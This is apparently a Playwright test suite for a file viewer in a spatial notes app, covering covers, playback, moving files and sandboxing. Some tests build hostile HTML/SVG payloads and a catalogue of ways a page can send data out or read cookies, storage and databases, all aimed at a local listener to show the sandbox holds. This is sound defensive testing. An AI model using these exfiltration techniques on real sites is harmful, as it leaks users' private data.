import { test, expect } from './hands.mjs'
import { listener } from './listener.mjs'
import { SVG, wav, webm } from './samples.mjs'
import { add, around, close, colorAt, covered, near, put, room, shown, twice, viewer } from './viewing.mjs'

test.use({ serviceWorkers: 'block' })

test('files: a file shows its cover', async ({ hands, page }) => {
  await hands.enter('Vacanza')
  for (const [name, body, color] of [['festa.webm', await webm(page), [255, 128, 0]], ['disegno.svg', SVG, [0, 128, 255]]]) {
    await add(hands, page, name, body); await covered(hands, name)
    const card = await hands.thing(name); expect(card.h / card.w, 'the picture takes its room').toBeGreaterThan(0.6)
    // a video has the button to play it in the middle: look beside it
    await expect.poll(async () => near(await colorAt(page, card.x + (name === 'festa.webm' ? card.w * 0.3 : 0), card.y - card.h * 0.12), color)).toBe(true)
    await hands.tap(card); await hands.tap(hands.button('Elimina'))
  }
  await add(hands, page, 'lista.txt', 'Pane\nLatte\nMele'); await covered(hands, 'lista.txt')
  await add(hands, page, 'canzone.wav', wav()); await page.waitForTimeout(500)
  expect((await hands.thing('canzone.wav')).o.cover, 'a sound has nothing to draw').toBeUndefined()
})

test('files: the card is there at once', async ({ hands, page }) => {
  let go; const wait = new Promise((ok) => { go = ok })
  await page.route(/\/assets\/text-.*\.js$/, async (r) => { await wait; await r.continue() })
  await hands.enter('Vacanza'); const card = await add(hands, page, 'lista.txt', 'Pane\nLatte')
  expect(card.o.cover).toBeUndefined(); await hands.tap(card); await expect(around(page)).toHaveText(['Apri', 'Scarica', 'Modifica', 'Elimina']); await hands.tap(await hands.emptySpot())
  go(); await covered(hands, 'lista.txt')
  await hands.tap(hands.button('Annulla')); expect(await hands.thing('lista.txt'), 'undoing takes away the file, not only its cover').toBeUndefined()
})

test('files: two taps open it, one closes it', { tag: '@layout' }, async ({ hands, page }) => {
  await hands.enter('Vacanza'); await add(hands, page, 'lista.txt', 'Pane\nLatte\nMele'); await covered(hands, 'lista.txt')
  const before = (await hands.state()).zoom; hands.count = 0
  await twice(hands, await hands.thing('lista.txt')); await expect(viewer(page)).toBeVisible(); await shown(page); hands.within(2); await expect(page.locator('#toast'), 'nothing over it').not.toHaveClass(/on/)
  await expect(room(page).locator('pre')).toHaveText('Pane\nLatte\nMele'); await expect(viewer(page).getByRole('heading')).toHaveText('lista.txt')
  const box = await viewer(page).boundingBox(), size = page.viewportSize(); expect(box).toEqual({ x: 0, y: 0, ...size })
  for (const b of await viewer(page).getByRole('button').all()) { const r = await b.boundingBox(); expect(Math.min(r.width, r.height)).toBeGreaterThanOrEqual(44) }
  hands.count = 0; await hands.tap(close(page)); hands.within(1); await expect(viewer(page)).toHaveCount(0); expect((await hands.state()).zoom, 'the map did not move').toBe(before)
  // from inside the file too, where the keyboard is
  await twice(hands, await hands.thing('lista.txt')); await shown(page); await page.keyboard.press('Escape'); await expect(viewer(page)).toHaveCount(0)
  expect((await hands.state()).here, 'one step back, not two').toBe('Vacanza')
  // what is typed while looking is not for the map
  await twice(hands, await hands.thing('lista.txt')); await shown(page); await close(page).focus(); await page.keyboard.press('q'); await hands.tap(close(page))
  await hands.keyboardNeverOpened()
})

test('files: a drawing gets bigger, the page does not', async ({ hands, page }) => {
  await hands.enter('Vacanza'); await add(hands, page, 'disegno.svg', SVG); await covered(hands, 'disegno.svg'); await twice(hands, await hands.thing('disegno.svg')); await shown(page)
  const { width, height } = page.viewportSize(), x = width / 2, y = height / 2, wide = async () => (await room(page).locator('img').boundingBox()).width
  await hands.pinch({ x, y }, 3)
  await expect.poll(wide).toBeGreaterThan(width * 1.2); expect(await page.evaluate(() => visualViewport.scale), 'the map could not be made small again').toBe(1)
  for (let i = 0; i < 2 && (await wide()) > width; i++) await page.mouse.dblclick(x, y)
  expect(await wide(), 'two taps bring it back').toBeLessThanOrEqual(width)
})

test('files: an unknown kind can still be downloaded', async ({ hands, page }) => {
  await hands.enter('Vacanza'); await add(hands, page, 'lezione.pptx', 'PK\x03\x04')
  const card = await hands.thing('lezione.pptx'); expect(card.h / card.w, 'no room kept for a picture that will not come').toBeLessThan(0.5)
  await hands.tap(card); await expect(around(page)).toHaveText(['Scarica', 'Modifica', 'Elimina']); await hands.tap(await hands.emptySpot())
  const [d] = await Promise.all([page.waitForEvent('download'), twice(hands, await hands.thing('lezione.pptx'))]); expect(d.suggestedFilename()).toBe('lezione.pptx')
  await expect(viewer(page)).toHaveCount(0)
})

test('files: a damaged one stops nothing else', async ({ hands, page }) => {
  await hands.enter('Vacanza')
  for (const name of ['rotta.mp3', 'rotto.webm', 'rotto.svg', 'rotto.txt']) {
    await add(hands, page, name, Buffer.from([1, 0, 2, 0, 0, 7, 0, 3])); await twice(hands, await hands.thing(name))
    await expect(viewer(page).getByRole('status')).toHaveText('Qui non riesco a mostrarlo, ma puoi scaricarlo', { timeout: 10_000 })
    const [d] = await Promise.all([page.waitForEvent('download'), hands.tap(viewer(page).getByRole('button', { name: 'Scarica' }))]); expect(d.suggestedFilename()).toBe(name)
    await hands.tap(close(page)); await hands.tap(await hands.thing(name)); await hands.tap(hands.button('Elimina'))
  }
  await add(hands, page, 'lista.txt', 'Pane'); await covered(hands, 'lista.txt')
})

test('files: what the browser reads needs no library', async ({ hands, page }) => {
  await hands.enter('Vacanza'); const video = await webm(page); let bytes = 0
  page.on('response', async (r) => { if (r.url().startsWith('http')) bytes += (await r.body().catch(() => '')).length })
  for (const [name, body, what] of [['canzone.wav', wav(), 'audio'], ['festa.webm', video, 'video'], ['disegno.svg', SVG, 'img'], ['conti.js', 'const a = 1', 'pre']]) {
    await add(hands, page, name, body); await twice(hands, await hands.thing(name)); await shown(page); await expect(room(page).locator(what)).toBeVisible()
    if (what === 'img') expect(await room(page).locator(what).evaluate((i) => i.naturalWidth)).toBeGreaterThan(0)
    await hands.tap(close(page)); await hands.tap(await hands.thing(name)); await hands.tap(hands.button('Elimina'))
  }
  expect(bytes).toBeGreaterThan(0); expect(bytes, 'all our own code').toBeLessThan(25_000)
})

test('files: nothing plays by itself', async ({ hands, page }) => {
  await hands.enter('Vacanza'); const video = await webm(page)
  for (const [name, body, what] of [['canzone.wav', wav(), 'audio'], ['festa.webm', video, 'video']]) {
    await add(hands, page, name, body); const m = room(page).locator(what), now = () => m.evaluate((m) => ({ paused: m.paused, at: m.currentTime, played: m.played.length }))
    // the second time is a file already seen, and played
    for (const time of ['first', 'second']) {
      await twice(hands, await hands.thing(name)); await shown(page); await page.waitForTimeout(1000)
      expect(await now(), `${what}, opened for the ${time} time`).toEqual({ paused: true, at: 0, played: 0 })
      const play = room(page).getByRole('button', { name: 'Riproduci' }), b = await play.boundingBox(); expect(Math.min(b.width, b.height)).toBeGreaterThanOrEqual(44); hands.count = 0
      await hands.tap({ x: b.x + b.width / 2, y: b.y + b.height / 2 }); hands.within(1)
      await expect.poll(async () => (await now()).at, 'one tap on play').toBeGreaterThan(0)
      await hands.tap(close(page)); await expect(viewer(page)).toHaveCount(0)
    }
  }
})

test('files: an old one gets its cover when opened', async ({ fresh, page }) => {
  // as before 0.6: whoever adds it makes no cover
  const chunk = /\/assets\/text-.*\.js$/, old = 'export default{draws:false,skill:()=>({})}'
  await page.route(chunk, (r) => r.fulfill({ contentType: 'text/javascript', body: old }))
  await add(fresh, page, 'lista.txt', 'Pane\nLatte'); await page.waitForTimeout(400); await page.evaluate(() => window.spaces.flush())
  await page.unroute(chunk); await page.reload(); await fresh.settle(); await expect.poll(() => fresh.thing('lista.txt')).toBeDefined()
  await page.evaluate(() => { window.covers = 0; new MutationObserver((l) => { for (const m of l) for (const n of m.addedNodes) if (n.className === 'cover-room') window.covers++ }).observe(document.body, { childList: true }) })
  const { cover, ...before } = (await fresh.thing('lista.txt')).o; expect(cover).toBeUndefined()
  // closed and opened again while the first cover is still on its way: here making one is slow
  await page.evaluate(() => { const real = HTMLCanvasElement.prototype.toBlob; HTMLCanvasElement.prototype.toBlob = function (...a) { setTimeout(() => real.apply(this, a), 1200) } })
  for (let i = 0; i < 2; i++) { await twice(fresh, await fresh.thing('lista.txt')); await shown(page); await page.keyboard.press('Escape'); await expect(viewer(page)).toHaveCount(0) }
  expect((await fresh.thing('lista.txt')).o.cover, 'not there yet').toBeUndefined()
  await covered(fresh, 'lista.txt'); await expect(page.locator('#undo'), 'nobody asked for it: nothing to undo').toBeHidden()
  const { cover: first, aspect, ...after } = (await fresh.thing('lista.txt')).o; expect(aspect).toBeGreaterThan(0); expect(after, 'nothing else has changed').toEqual(before)
  await twice(fresh, await fresh.thing('lista.txt')); await shown(page); await page.waitForTimeout(500); expect((await fresh.thing('lista.txt')).o.cover).toBe(first); expect(await page.evaluate(() => window.covers), 'made once').toBe(1)
})

test('files: a page is shown as words, never run', async ({ hands, page }) => {
  const evil = await listener(), u = evil.url
  const html = `<!DOCTYPE html><title>x</title><script>top.hacked=1;fetch('${u}/script')</script><img src="${u}/img" onerror="fetch('${u}/onerror')"><iframe src="${u}/frame"></iframe><meta http-equiv="refresh" content="0;url=${u}/refresh">`
  const svg = `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="300" height="200" onload="fetch('${u}/onload')"><script>top.hacked=1;fetch('${u}/script')</script><image href="${u}/img" width="9" height="9"/><style>@import url(${u}/css);rect{fill:url(${u}/fill#a)}</style><use xlink:href="${u}/use#a"/><foreignObject width="99" height="99"><img xmlns="http://www.w3.org/1999/xhtml" src="${u}/inner" onerror="top.hacked=1"/></foreignObject><rect width="50" height="50" fill="red"/></svg>`
  await hands.enter('Vacanza'); const title = await page.title()
  for (const [name, body] of [['pagina.html', html], ['disegno.svg', svg]]) {
    await add(hands, page, name, body); await twice(hands, await hands.thing(name)); await shown(page)
    if (name === 'pagina.html') await expect(room(page).locator('pre')).toHaveText(html); else await expect(room(page).locator('img')).toBeVisible()
    await page.waitForTimeout(400); await hands.tap(close(page))
  }
  expect(await page.evaluate(() => window.hacked)).toBeUndefined(); expect(await page.title()).toBe(title); expect(evil.knocks).toEqual([])
  // the same page, opened as a page, does knock: the listener works
  const other = await page.context().newPage(); await other.setContent(html); await expect.poll(() => evil.knocks.length).toBeGreaterThan(0); evil.close()
})

/** Everything a page can try to get out, or to read what is not its own. Each one says what it got. */
const attempts = ({ url, stun }) => {
  const html = (s) => document.body.insertAdjacentHTML('beforeend', s), later = (ms) => new Promise((ok) => setTimeout(ok, ms))
  const rtc = `const p=new RTCPeerConnection({iceServers:[{urls:'${stun}'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))`
  const reach = {
    fetch: () => fetch(`${url}/fetch`), beacon: () => navigator.sendBeacon(`${url}/beacon`, 'x'), image: () => { new Image().src = `${url}/image` }, socket: () => new WebSocket(`${url.replace('http', 'ws')}/socket`), events: () => new EventSource(`${url}/events`),
    markup: () => html(`<link rel=preconnect href=${url}><link rel=stylesheet href=${url}/css><link rel=prefetch href=${url}/prefetch><link rel=preload as=image href=${url}/preload><style>@import url(${url}/import);@font-face{font-family:z;src:url(${url}/font)}p{font-family:z;background:url(${url}/bg)}</style><p>x</p><iframe src=${url}/frame></iframe><object data=${url}/object></object><embed src=${url}/embed><video src=${url}/video></video><form action=${url}/form></form><a href=${url}/link ping=${url}/ping>x</a>`),
    popup: () => window.open(`${url}/popup`),
    script: () => { const s = document.createElement('script'); s.src = `${url}/script`; document.head.append(s) }, inline: () => { const s = document.createElement('script'); s.textContent = `new Image().src='${url}/inline'`; document.head.append(s) },
    worker: () => new Worker(URL.createObjectURL(new Blob([`fetch('${url}/worker')`]))), rtc: () => (0, eval)(rtc),
    child: () => { const f = document.createElement('iframe'); f.srcdoc = `<script>${rtc}</` + 'script>'; document.body.append(f) }, childRealm: () => { const f = document.createElement('iframe'); document.body.append(f); new f.contentWindow.RTCPeerConnection({ iceServers: [{ urls: stun }] }).createDataChannel('x') },
  }
  const read = {
    storage: () => localStorage.getItem('secret'), cookies: () => document.cookie, caches: () => caches.keys(), database: () => new Promise((ok, no) => { const r = indexedDB.open('spaces'); r.onsuccess = () => ok('open'); r.onerror = () => no(r.error) }),
    app: () => top.document.title, state: () => top.spaces.state(), around: () => parent.document.title, workers: () => navigator.serviceWorker.getRegistrations(),
  }
  // these make the page go away: last
  const leave = {
    form: () => document.forms[0].submit(), link: () => document.querySelector('a[ping]').click(),
    top: () => { top.location = `${url}/top` }, parent: () => { parent.location = `${url}/parent` }, refresh: () => document.head.insertAdjacentHTML('beforeend', `<meta http-equiv=refresh content="0;url=${url}/refresh">`),
    data: () => { location = `data:text/html,<img src=${url}/data>` }, blob: () => { location = URL.createObjectURL(new Blob([`<img src=${url}/blob>`], { type: 'text/html' })) }, self: () => { location = `${url}/self` },
  }
  const all = async (what, ms) => { const got = []; for (const [name, f] of Object.entries(what)) try { const v = await Promise.race([f(), later(ms)]); if (v !== '' && v !== null && v !== undefined) got.push(name) } catch { /* refused */ } return got }
  return { read: () => all(read, 500), reach: () => all(reach, 150), leave: () => all(leave, 80) }
}

// the worst case: whoever reads the file is no longer ours, as with a flaw in a library. The real app, with a hostile reader in place of the one for text
test('files: a reader is closed in', async ({ page, baseURL }) => {
  const evil = await listener(), args = JSON.stringify({ url: evil.url, stun: evil.stun }), dialogs = []
  page.on('dialog', (d) => { dialogs.push(d.message()); void d.dismiss() })
  const hostile = `export default{draws:true,skill:()=>{const t=(${attempts})(${args});return{
    async show(f,{page}){const p=document.createElement('p');p.id='got';p.textContent=JSON.stringify(await t.read());page.append(p);setTimeout(async()=>{alert(1);await t.reach();p.textContent+=' tried';setTimeout(t.leave,1000)},300)},
    async cover(){await t.reach();setTimeout(t.leave);const c=document.createElement('canvas');c.width=c.height=10;return c}}}}`
  await page.route(/\/assets\/text-.*\.js$/, (r) => r.fulfill({ contentType: 'text/javascript', body: hostile }))
  await page.goto('/?demo'); await page.waitForFunction(() => window.spaces && !window.spaces.state().moving); await page.evaluate(() => { localStorage.setItem('secret', 'mine'); document.cookie = 'secret=mine' })
  const tap = (p) => page.mouse.click(p.x, p.y), thing = () => page.evaluate(() => window.spaces.state().items.find((i) => i.text === 'lista.txt'))
  await put(page, 'lista.txt', 'Pane'); await expect.poll(async () => (await thing())?.o.cover, { timeout: 15_000 }).toBeTruthy()
  await page.waitForTimeout(700); expect(evil.knocks, 'while making the cover').toEqual([])
  const t = await thing(); await tap(t); await tap(t); await shown(page)
  await expect(room(page).locator('#got'), 'nothing of ours was read').toHaveText('[] tried', { timeout: 8_000 })
  await page.waitForTimeout(2200); expect(evil.knocks, 'while open').toEqual([]); expect(dialogs).toEqual([])
  expect(page.url()).toBe(`${baseURL}/?demo`); expect(page.context().pages()).toHaveLength(1)
  await close(page).click(); await expect(viewer(page)).toHaveCount(0)
  // the same attempts in a page of its own do get out: this test can fail
  const free = await page.context().newPage(); await free.goto('/?demo'); await free.waitForFunction(() => window.spaces)
  const got = await free.evaluate(`(async()=>{const t=(${attempts})(${args}),got=await t.read();await t.reach();return got})()`); expect(got).toEqual(expect.arrayContaining(['storage', 'cookies', 'database', 'app', 'state']))
  await expect.poll(() => ['GET /fetch', 'POST /beacon', 'GET /image', 'GET /socket', 'GET /frame', 'GET /worker', 'GET /inline', 'udp'].filter((k) => !evil.knocks.some((n) => n.startsWith(k)))).toEqual([])
  evil.close()
})

test('files: what works behind a reader is closed in, and has an end', async ({ hands, page }, { project }) => {
  test.skip(project.name !== 'phone', 'it waits half a minute, and no screen changes it'); test.setTimeout(80_000)
  const evil = await listener()
  /** Runs in a worker of the room: whatever it can read, and every way out it has. */
  const out = async (url) => {
    const got = [], tries = { fetch: () => fetch(`${url}/w-fetch`, { mode: 'no-cors' }), script: () => importScripts(`${url}/w-script`), module: () => import(`${url}/w-module`), socket: () => new WebSocket(url.replace('http', 'ws') + '/w-socket'), events: () => new EventSource(`${url}/w-events`), worker: () => new Worker(`${url}/w-worker`),
      ask: () => { const x = new XMLHttpRequest(); x.open('GET', `${url}/w-ask`, false); x.send() }, transport: () => new WebTransport(url.replace('http:', 'https:')).ready }
    for (const f of Object.values(tries)) try { await Promise.race([f(), new Promise((ok) => setTimeout(ok, 300))]) } catch { /* closed */ }
    try { await new Promise((ok, no) => { const r = indexedDB.open('spaces'); r.onsuccess = ok; r.onerror = no }); got.push('database') } catch { /* closed */ }
    try { await caches.keys(); got.push('saved copy') } catch { /* closed */ }
    return JSON.stringify(got)
  }
  const body = `export default{draws:false,skill:()=>({async show(f,room){const p=document.createElement('p');p.id='got';room.page.append(p);p.textContent=await room.work([],${JSON.stringify(String(out))},${JSON.stringify(evil.url)});room.work([],'()=>{for(;;);}').then(()=>{},(e)=>{p.textContent+=' '+e.message})}})}`
  await page.route(/\/assets\/text-.*\.js$/, (r) => r.fulfill({ contentType: 'text/javascript', body }))
  await hands.enter('Vacanza'); await add(hands, page, 'lista.txt', 'Pane'); await twice(hands, await hands.thing('lista.txt')); await shown(page); const got = room(page).locator('#got')
  await expect(got).toHaveText('[]'); await page.waitForTimeout(500); expect(evil.knocks).toEqual([])
  // it never finishes: the page around it answers all the same, and after half a minute it is stopped
  await got.click(); await expect(got).toHaveText('[] too long', { timeout: 33_000 })
  const outside = await page.context().newPage(); await outside.goto('/?demo'); await outside.waitForFunction(() => window.spaces)
  const free = await outside.evaluate(`new Promise((ok)=>{const w=new Worker(URL.createObjectURL(new Blob(['onmessage=async(e)=>postMessage(await('+${JSON.stringify(String(out))}+')(e.data))'])));w.onmessage=(e)=>ok(e.data);w.postMessage(${JSON.stringify(evil.url)})})`)
  expect(JSON.parse(free), 'this test can fail').toEqual(['database', 'saved copy']); for (const k of ['fetch', 'script', 'ask']) expect(evil.knocks.join()).toContain(`w-${k}`)
  evil.close()
})

test('files: they move with their space', async ({ hands, page }) => {
  await hands.enter('Idee di Natale'); await add(hands, page, 'lista.txt', 'Pane\nLatte'); await covered(hands, 'lista.txt')
  const was = (await hands.thing('lista.txt')).o
  // the whole space goes into another one: it is a copy, in another document
  await hands.tap(page.locator('#exit')); await hands.drag(await hands.space('Idee di Natale'), [() => hands.space('La città nebbiosa')])
  await expect.poll(async () => (await hands.thing('lista.txt'))?.in).toBe('La città nebbiosa / Idee di Natale')
  const now = await hands.thing('lista.txt'); expect(now.o.cover).toBeTruthy(); expect(now.o.cover).not.toBe(was.cover); expect(now.o.ref).not.toBe(was.ref)
  await hands.enter('La città nebbiosa / Idee di Natale'); await twice(hands, await hands.thing('lista.txt')); await shown(page); await expect(room(page).locator('pre')).toHaveText('Pane\nLatte')
})

test('files: taken elsewhere, one goes with its cover', async ({ hands, page }) => {
  await hands.enter('Vacanza'); await add(hands, page, 'lista.txt', 'Pane\nLatte'); await covered(hands, 'lista.txt')
  const was = (await hands.thing('lista.txt')).o
  // out of the space, on the map: another document
  await hands.drag(await hands.thing('lista.txt'), [{ x: 80, y: 38, wait: 1700 }, () => hands.emptySpot()])
  await expect.poll(async () => (await hands.thing('lista.txt'))?.in).toBe('')
  const now = (await hands.thing('lista.txt')).o; expect(now.cover).toBeTruthy(); expect(now.cover).not.toBe(was.cover); expect(now.ref).not.toBe(was.ref)
  await twice(hands, await hands.thing('lista.txt')); await shown(page); await expect(room(page).locator('pre')).toHaveText('Pane\nLatte')
})

test('files: moved together, each keeps its cover', async ({ hands, page }) => {
  const colors = { 'mare.svg': [0, 128, 255], 'sole.svg': [255, 128, 0] }, names = Object.keys(colors)
  await hands.enter('Vacanza'); const before = (await hands.state()).spaces.length
  for (const name of names) {
    await add(hands, page, name, SVG.replaceAll('#0080ff', `rgb(${colors[name]})`)); await covered(hands, name)
    // what is added arrives in the middle: the first makes room for the other
    if (name === names[0]) { const t = await hands.thing(name); await hands.drag(t, [{ x: t.x, y: t.y - 140 }]) }
  }
  const all = async () => { const l = []; for (const n of names) l.push(await hands.thing(n)); return l }, was = await all()
  const where = (path) => expect.poll(async () => (await all()).map((t) => t?.in)).toEqual([path, path])
  const choose = async () => { await hands.hold(await hands.thing(names[0])); await hands.tap(hands.button('Scegline altre')); await hands.tap(await hands.thing(names[1])); expect((await hands.state()).picked).toEqual(was.map((t) => t.id)) }
  const out = () => hands.tap(page.getByRole('button', { name: /^Esci da/ }))
  /** Copies, in another document, and each with its own picture on it. */
  const dressed = async (path) => {
    await where(path); await hands.enter(path)
    for (const [i, t] of (await all()).entries()) { expect(t.o.cover).toBeTruthy(); expect(t.o.cover).not.toBe(was[i].o.cover); expect(t.o.ref).not.toBe(was[i].o.ref); await expect.poll(async () => near(await colorAt(page, t.x, t.y - t.h * 0.12), colors[names[i]]), names[i]).toBe(true) }
  }
  /** One tap brings everything back as it was. */
  const back = async () => { hands.count = 0; await hands.tap(hands.button('Annulla')); hands.within(1); await where('Vacanza'); expect((await all()).map((t) => t.o)).toMatchObject(was.map((t) => t.o)); expect((await hands.state()).spaces.length).toBe(before) }

  await choose(); await hands.tap(hands.button('Sposta')); await out(); await hands.tap(await hands.space('Idee di Natale'))
  await dressed('Idee di Natale'); await back(); await out(); await hands.enter('Vacanza')
  // a new space out on the map has a document of its own
  await choose(); await out(); await hands.tap(hands.button('Nuovo spazio')); await where('da nominare'); await page.keyboard.press('Escape')
  await dressed('da nominare'); await back()
})
